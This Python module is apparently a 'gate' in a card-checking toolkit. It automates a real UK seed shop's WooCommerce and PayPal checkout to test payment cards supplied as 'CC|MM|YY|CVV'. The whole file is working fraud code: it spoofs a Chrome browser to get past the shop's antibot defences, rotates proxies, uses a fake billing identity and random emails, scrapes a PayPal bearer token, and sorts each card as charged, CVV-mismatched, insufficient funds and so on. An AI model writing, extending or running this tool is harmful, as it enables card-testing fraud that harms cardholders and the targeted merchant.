"""paypal_7usd.py — PayPal $7 Charge (organicseedspecialists.co.uk).

WooCommerce + PayPal Commerce Platform Card Fields (PPCP) checkout flow.
Uses curl_cffi (site sits behind aggressive antibot; plain requests gets 403'd).

MONTANA-compatible: returns {status, message, result_type, card_info, proxy_ip}.
"""
from __future__ import annotations

import os
import re
import time
from urllib.parse import unquote

from curl_cffi import requests as curl_requests

try:
    from gates.luma import (
        get_cached_bin_info, format_proxy_for_requests,
        get_proxy_display_name, get_available_proxy, release_proxy,
    )
except Exception:
    def get_cached_bin_info(_): return {}
    def format_proxy_for_requests(_): return None
    def get_proxy_display_name(p): return p
    def get_available_proxy(ip_only=False): return None
    def release_proxy(p): pass

SITE        = "https://organicseedspecialists.co.uk"
CHECKOUT    = f"{SITE}/checkout/"
PRODUCT_ID  = "2033"
IMPERSONATE = "chrome"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36 Edg/156.0.0.0")
PAYPAL_CLIENT_ID = "BAAw9f00hmeKwO126DyPCRNb_0X3TrLs5v1LDlANrLeU9lS3Em-rHxTmQK0MCWzHxWjgV_DJn7b3l_g1mA"

BILLING_BASE = {
    "first_name": "Matt", "last_name": "Henry", "company": "",
    "address_1": "127 allen street", "address_2": "",
    "city": "New York", "state": "", "postcode": "LS6 2QH",
    "country": "GB", "phone": "",
}


def _ret(status, message, result_type, card_info, proxy_display):
    return {"status": status, "message": message, "result_type": result_type,
            "card_info": card_info, "proxy_ip": proxy_display}


def _bin_info(cc):
    try:
        b = get_cached_bin_info(cc)
        return {
            "scheme": b.get("brand", "Unknown"),
            "type": b.get("type", "Unknown"),
            "country_full_name": b.get("country_name", "Unknown"),
            "country_flag": b.get("country_flag", "🌍"),
            "bank_name": b.get("bank", "Unknown"),
            "level": b.get("level", "Unknown"),
            "bin_format": b.get("bin_format", f"{cc[:6]} - Unknown"),
        }
    except Exception:
        return {}


def _make_session(proxy_str):
    s = curl_requests.Session(impersonate=IMPERSONATE)
    if proxy_str:
        try:
            p = format_proxy_for_requests(proxy_str)
            if p:
                s.proxies = p
        except Exception:
            pass
    return s


def _extract_nonces(html):
    html = unquote(html or "")
    # Prefer the WC Blocks store-api nonce, then fall back to generic "Nonce"
    store = (
        re.search(r'"storeApiNonce"\s*:\s*"([A-Za-z0-9]+)"', html) or
        re.search(r'storeApiNonce["\']?\s*[:=]\s*["\']([A-Za-z0-9]+)["\']', html) or
        re.search(r'"Nonce"\s*:\s*"([^"]+)"', html)
    )
    wp    = re.search(r'createNonceMiddleware\(["\']([^"\']+)["\']\)', html)
    return {
        "store_api_nonce": store.group(1) if store else None,
        "wp_api_nonce":    wp.group(1)    if wp    else None,
    }


def _wc_error_msg(data):
    """Extract the human-readable WC error from a failed Store API response."""
    if not isinstance(data, dict):
        return str(data)[:200] if data else "empty body"
    msg = data.get("message")
    code = data.get("code")
    if msg:
        # some errors chain: "Invalid parameter(s): ..." — keep it readable
        if code:
            return f"{code}: {msg}"
        return str(msg)
    if code:
        return str(code)
    return str(data)[:200]

def _extract_bearer(session, checkout_referer):
    sid = f"uid_{os.urandom(5).hex()}_{int(time.time() * 1000)}"
    url = (f"https://www.paypal.com/smart/card-field?type=number&clientID={PAYPAL_CLIENT_ID}"
           f"&sessionID={sid}&clientMetadataID={sid}&env=production")
    try:
        r = session.get(url, headers={"user-agent": UA, "referer": checkout_referer}, timeout=20)
    except Exception:
        return None, sid
    hits = re.findall(r"A21[A-Za-z0-9_\-]{40,200}", r.text or "")
    return (hits[0] if hits else None), sid


def _rand_email():
    return f"u{os.urandom(4).hex()}@gmail.com"


def _pp_details_text(pp_json):
    """Extract the true decline text from a PayPal confirm-payment-source response.

    PayPal puts the actionable text under details[].description; details[].issue
    is the code (e.g. PAYER_CANNOT_PAY). Prefer description, fall back to issue,
    then to the top-level message.
    """
    if not isinstance(pp_json, dict):
        return ""
    parts = []
    for d in (pp_json.get("details") or []):
        if isinstance(d, dict):
            desc = str(d.get("description") or "").strip()
            if desc:
                parts.append(desc)
            else:
                issue = str(d.get("issue") or "").strip()
                if issue:
                    parts.append(issue)
    if not parts:
        m = str(pp_json.get("message") or "").strip()
        if m:
            parts.append(m)
    return " | ".join(parts)


def _wc_error_msg(data):
    """Human-readable WC Store API error from a failed response body."""
    if not isinstance(data, dict):
        return str(data)[:200] if data else "empty body"
    msg = data.get("message")
    code = data.get("code")
    if msg and code:
        return f"{code}: {msg}"
    if msg:
        return str(msg)
    if code:
        return str(code)
    return str(data)[:200]


_REASON_RE = re.compile(
    r'\bReason:\s*(.+?)(?:\.\s*(?:Please|Try|You|Contact|Check)\b|$)',
    re.I,
)


def _extract_wc_reason(wc_msg):
    """Pull the real issuer verdict out of a WC checkout_process_payment_error.

    WC wraps PayPal's capture response in its own error string:
      'There was an error processing your payment. Reason: Account closed. Please use another card.'
    The 'Reason: X' part is the card's actual verdict — 'Account closed',
    'Insufficient funds', 'Do not honor', 'Expired card', etc.
    """
    if not wc_msg:
        return ""
    m = _REASON_RE.search(wc_msg)
    if m:
        return m.group(1).strip()
    if 'Reason:' in wc_msg:
        return wc_msg.split('Reason:', 1)[-1].strip()
    return ""


def _classify_decline_text(text):
    """Bucket a raw decline string into MONTANA result_type + display message."""
    if not text:
        return "DECLINED", ""
    low = text.lower()
    if "insufficient" in low or "not enough" in low:
        return "INSUFFICIENT_FUNDS", text
    if any(k in low for k in ("cvv", "cvc", "security code", "cvv2")):
        return "CCN", text
    if "expired" in low:
        return "EXPIRED", text
    if any(k in low for k in ("3d secure", "3ds", "authentication", "challenge")):
        return "OTP", text
    return "DECLINED", text


def _classify_paypal(pp_status, pp_json, final_json, final_http):
    raw = _pp_details_text(pp_json)

    # ── 1) PayPal rejected the card before WC capture ──
    if pp_status not in ("APPROVED", "COMPLETED", "PAYER_ACTION_REQUIRED"):
        rt, msg = _classify_decline_text(raw)
        if msg:
            return rt, msg
        return "DECLINED", (pp_json.get("name") or "ORDER_NOT_APPROVED")

    if pp_status == "PAYER_ACTION_REQUIRED":
        return "OTP", raw or "3DS Required (PAYER_ACTION_REQUIRED)"

    # ── 2) PayPal approved → WC runs the capture (this is where the bank answers) ──
    if final_http in (200, 201) and isinstance(final_json, dict):
        pr = final_json.get("payment_result") or {}
        pstatus = (pr.get("payment_status") or "").lower()
        if pstatus in ("success", "completed", "processing", "pending"):
            return "CHARGE", "Charged (PayPal $7) 🔥"

        oid = final_json.get("order_id") or final_json.get("id")
        if oid:
            ost = (final_json.get("status") or "").lower()
            if ost in ("processing", "completed", "on-hold", "pending"):
                return "CHARGE", f"Charged (order {oid})"

    # ── 3) WC 400 (or 2xx without capture result) → extract the real reason ──
    wc_msg = _wc_error_msg(final_json) if final_json is not None else ""
    reason = _extract_wc_reason(wc_msg)
    if reason:
        rt, msg = _classify_decline_text(reason)
        return rt, msg
    if wc_msg:
        return "DECLINED", wc_msg[:150]
    return "DECLINED", (raw or pp_json.get("name") or "PP_APPROVED_PENDING_WC")
def paypal_7usd_check(ccx, proxy_str=None):
    using_default = False
    if proxy_str == "":
        proxy_str = None
    elif not proxy_str:
        proxy_str = get_available_proxy(ip_only=True)
        using_default = bool(proxy_str)

    proxy_display = "Direct"
    if proxy_str:
        try:
            proxy_display = get_proxy_display_name(proxy_str)
        except Exception:
            proxy_display = proxy_str

    try:
        parts = re.sub(r"[^0-9|]+", "", str(ccx or "")).split("|")
        if len(parts) < 4:
            return _ret("declined", "INVALID_FORMAT", "ERROR", {}, proxy_display)
        cc, mm, yy, cvv = (parts[0].strip(), parts[1].strip().zfill(2),
                           parts[2].strip(), parts[3].strip())
        if len(yy) == 2:
            yy = "20" + yy
        elif len(yy) != 4:
            return _ret("declined", "Invalid year", "ERROR", {}, proxy_display)
        full_exp = f"{yy}-{mm}"
        if not (13 <= len(cc) <= 19):
            return _ret("declined", "Invalid card number", "ERROR", {}, proxy_display)

        card_info = _bin_info(cc)
        billing = dict(BILLING_BASE)
        billing["email"] = _rand_email()
        session = _make_session(proxy_str)

        # 1) add to cart
        try:
            session.post(
                f"{SITE}/",
                params={"wc-ajax": "wcpt_cart"},
                headers={
                    "accept": "*/*",
                    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                    "origin": SITE,
                    "referer": f"{SITE}/category-organic-herb-seed/",
                    "user-agent": UA,
                    "x-requested-with": "XMLHttpRequest",
                },
                data={
                    f"wcpt_payload[products][{PRODUCT_ID}]": "1",
                    "wcpt_payload[wcpt_cart_call_id]": "1",
                    "wcpt_payload[cart_widget_permitted]": "true",
                    "lang": "",
                },
                timeout=25,
            )
        except Exception as e:
            return _ret("error", f"cart_add: {str(e)[:80]}", "ERROR", card_info, proxy_display)

        # 2) checkout page + nonces
        try:
            r = session.get(
                CHECKOUT,
                headers={
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "referer": f"{SITE}/category-organic-herb-seed/",
                    "user-agent": UA,
                },
                timeout=25,
            )
            nonces = _extract_nonces(r.text)
        except Exception as e:
            return _ret("error", f"checkout_get: {str(e)[:80]}", "ERROR", card_info, proxy_display)

        if not nonces.get("store_api_nonce") or not nonces.get("wp_api_nonce"):
            return _ret("error", "nonce_extract_failed", "ERROR", card_info, proxy_display)

        # 3) set billing/shipping
        expected_total = "670"
        try:
            r = session.post(
                f"{SITE}/wp-json/wc/store/v1/batch",
                params={"_locale": "site"},
                headers={
                    "accept": "application/json, */*;q=0.1",
                    "content-type": "application/json",
                    "nonce": nonces["store_api_nonce"],
                    "x-wc-store-api-nonce": nonces["store_api_nonce"],
                    "origin": SITE,
                    "referer": CHECKOUT,
                    "user-agent": UA,
                    "x-wp-nonce": nonces["wp_api_nonce"],
                },
                json={"requests": [{
                    "path": "/wc/store/v1/cart/update-customer",
                    "method": "POST",
                    "data": {"billing_address": billing, "shipping_address": billing},
                    "cache": "no-store",
                    "body": {"billing_address": billing, "shipping_address": billing},
                    "headers": {"Nonce": nonces["store_api_nonce"]},
                }]},
                timeout=25,
            )
            batch = r.json()
        except Exception as e:
            return _ret("error", f"billing_set: {str(e)[:80]}", "ERROR", card_info, proxy_display)

        try:
            body0 = (batch.get("responses") or [{}])[0].get("body") or {}
            if not body0.get("items"):
                return _ret("error", f"cart_empty: {_wc_error_msg(batch)[:100]}",
                            "ERROR", card_info, proxy_display)
            tot = (body0.get("totals") or {}).get("total_price")
            if isinstance(tot, int) and tot > 0:
                expected_total = str(tot)
        except Exception:
            pass
        try:
            errors_logger.info(
                f"[paypal_7usd] batch totals={((body0.get('totals') or {}).get('total_price'))} "
                f"expected_total={expected_total} items={len(body0.get('items') or [])}"
            )
        except Exception:
            pass

        # 4) create PayPal order
        try:
            r = session.post(
                f"{SITE}/",
                params={"wc-ajax": "wc_ppcp_frontend_request",
                        "path": "/wc-ppcp/v1/cart/order", "_locale": "user"},
                headers={
                    "accept": "application/json, */*;q=0.1",
                    "content-type": "application/json",
                    "origin": SITE,
                    "referer": CHECKOUT,
                    "user-agent": UA,
                    "x-wp-nonce": nonces["wp_api_nonce"],
                },
                json={
                    "payment_method": "ppcp_card",
                    "ppcp_card_save_payment": False,
                    "address_provided": True,
                    "checkout_blocks": True,
                    "context": "checkout",
                    "shipping_first_name": billing["first_name"],
                    "shipping_last_name":  billing["last_name"],
                    "shipping_address_1":  billing["address_1"],
                    "shipping_address_2":  billing["address_2"],
                    "shipping_postcode":   billing["postcode"],
                    "shipping_city":       billing["city"],
                    "shipping_state":      billing["state"] or "united kingdom",
                    "shipping_country":    billing["country"],
                    "billing_first_name":  billing["first_name"],
                    "billing_last_name":   billing["last_name"],
                    "billing_address_1":   billing["address_1"],
                    "billing_address_2":   billing["address_2"],
                    "billing_postcode":    billing["postcode"],
                    "billing_city":        billing["city"],
                    "billing_state":       billing["state"] or "united kingdom",
                    "billing_country":     billing["country"],
                    "billing_email":       billing["email"],
                    "billing_phone":       billing["phone"],
                    "billing_company":     billing["company"],
                },
                timeout=25,
            )
            pp_data = r.json()
            if isinstance(pp_data, str):
                order_key = pp_data.strip()
            elif isinstance(pp_data, dict):
                order_key = (pp_data.get("id") or pp_data.get("order_id")
                             or (pp_data.get("data") or {}).get("id"))
            else:
                order_key = str(pp_data).strip()
            if not order_key:
                return _ret("declined", "no_paypal_order_key", "DECLINED", card_info, proxy_display)
        except Exception as e:
            return _ret("error", f"paypal_order: {str(e)[:80]}", "ERROR", card_info, proxy_display)

        # 5) fetch A21 bearer
        bearer, pp_sid = _extract_bearer(session, CHECKOUT)
        if not bearer:
            return _ret("declined", "bearer_failed", "DECLINED", card_info, proxy_display)

        # 6) confirm payment source
        try:
            r = session.post(
                f"https://www.paypal.com/v2/checkout/orders/{order_key}/confirm-payment-source",
                headers={
                    "accept": "application/json",
                    "authorization": f"Bearer {bearer}",
                    "content-type": "application/json",
                    "origin": "https://www.paypal.com",
                    "paypal-client-metadata-id": pp_sid,
                    "prefer": "return=representation",
                    "user-agent": UA,
                },
                json={"payment_source": {"card": {
                    "number": cc,
                    "security_code": cvv,
                    "expiry": full_exp,
                    "billing_address": {
                        "address_line_1": billing["address_1"],
                        "admin_area_1":   billing["state"] or "united kingdom",
                        "admin_area_2":   billing["city"],
                        "postal_code":    billing["postcode"],
                        "country_code":   billing["country"],
                    },
                    "name": f"{billing['first_name']} {billing['last_name']}".upper(),
                }}},
                timeout=30,
            )
            pp_confirm = r.json()
            pp_http = r.status_code
        except Exception as e:
            return _ret("error", f"pp_confirm: {str(e)[:80]}", "ERROR", card_info, proxy_display)

        pp_status = (pp_confirm.get("status") or "").upper()

        rt, msg = _classify_paypal(pp_status, pp_confirm, None, 0)
        if rt in ("CCN", "INSUFFICIENT_FUNDS", "EXPIRED", "OTP"):
            return _ret("approved", msg, rt, card_info, proxy_display)
        if pp_http >= 400 or pp_confirm.get("name") or pp_status not in (
                "APPROVED", "COMPLETED", "PAYER_ACTION_REQUIRED"):
            return _ret("declined", msg, rt, card_info, proxy_display)

        # 7) final WooCommerce checkout
        order_key = pp_confirm.get("id") or order_key

        # Refresh nonce right before checkout — PayPal flow consumes time and
        # the store-api nonce can be consumed/rotated by the batch call above.
        try:
            r2 = session.get(
                CHECKOUT,
                headers={
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "referer": CHECKOUT,
                    "user-agent": UA,
                },
                timeout=20,
            )
            fresh = _extract_nonces(r2.text)
            if fresh.get("store_api_nonce"):
                nonces["store_api_nonce"] = fresh["store_api_nonce"]
            if fresh.get("wp_api_nonce"):
                nonces["wp_api_nonce"] = fresh["wp_api_nonce"]
        except Exception:
            pass

        shipping_only = {k: v for k, v in billing.items() if k != "email"}
        try:
            r = session.post(
                f"{SITE}/wp-json/wc/store/v1/checkout",
                params={"_locale": "site"},
                headers={
                    "accept": "application/json, */*;q=0.1",
                    "content-type": "application/json",
                    "nonce": nonces["store_api_nonce"],
                    "x-wc-store-api-nonce": nonces["store_api_nonce"],
                    "origin": SITE,
                    "referer": CHECKOUT,
                    "user-agent": UA,
                    "x-wp-nonce": nonces["wp_api_nonce"],
                },
                json={
                    "additional_fields": {},
                    "billing_address": billing,
                    "create_account": False,
                    "customer_note": "",
                    "customer_password": "",
                    "extensions": {"woocommerce/order-attribution": {
                        "source_type": "typein",
                        "referrer": f"{SITE}/shop-page/",
                        "utm_campaign": "(none)", "utm_source": "(direct)",
                        "utm_medium": "(none)", "utm_content": "(none)",
                        "utm_id": "(none)", "utm_term": "(none)",
                        "utm_source_platform": "(none)",
                        "utm_creative_format": "(none)",
                        "utm_marketing_tactic": "(none)",
                        "session_entry": f"{SITE}/shop-page/",
                        "session_start_time": time.strftime("%Y-%m-%d %H:%M:%S"),
                        "session_pages": "9",
                        "session_count": "1",
                        "user_agent": UA,
                    }},
                    "shipping_address": shipping_only,
                    "expected_total": expected_total,
                    "payment_method": "ppcp_card",
                    "payment_data": [
                        {"key": "ppcp_card_payment_token", "value": order_key},
                        {"key": "ppcp_card_paypal_order_id", "value": order_key},
                        {"key": "wc-ppcp_card-new-payment-method", "value": False},
                    ],
                },
                timeout=30,
            )
            final_json = r.json()
            final_http = r.status_code
        except Exception as e:
            return _ret("error", f"wc_checkout: {str(e)[:80]}", "ERROR", card_info, proxy_display)

        if final_http >= 400:
            try:
                errors_logger.error(
                    f"[paypal_7usd] WC {final_http} body="
                    f"{str(final_json)[:600]} expected_total={expected_total} "
                    f"pp_status={pp_status} order_key={order_key}"
                )
            except Exception:
                pass

        rt, msg = _classify_paypal(pp_status, pp_confirm, final_json, final_http)
        if rt == "CHARGE":
            return _ret("approved", msg, "CHARGE", card_info, proxy_display)
        if rt in ("CCN", "INSUFFICIENT_FUNDS", "EXPIRED", "OTP"):
            return _ret("approved", msg, rt, card_info, proxy_display)
        return _ret("declined", msg, "DECLINED", card_info, proxy_display)

    except Exception as e:
        return _ret("error", str(e)[:120], "ERROR", {}, proxy_display)
    finally:
        if using_default and proxy_str:
            try:
                release_proxy(proxy_str)
            except Exception:
                pass


if __name__ == "__main__":
    import sys, json
    raw = sys.argv[1] if len(sys.argv) > 1 else input("CC|MM|YY|CVV: ").strip()
    px  = sys.argv[2] if len(sys.argv) > 2 else None
    print(json.dumps(paypal_7usd_check(raw, px), indent=2, ensure_ascii=False))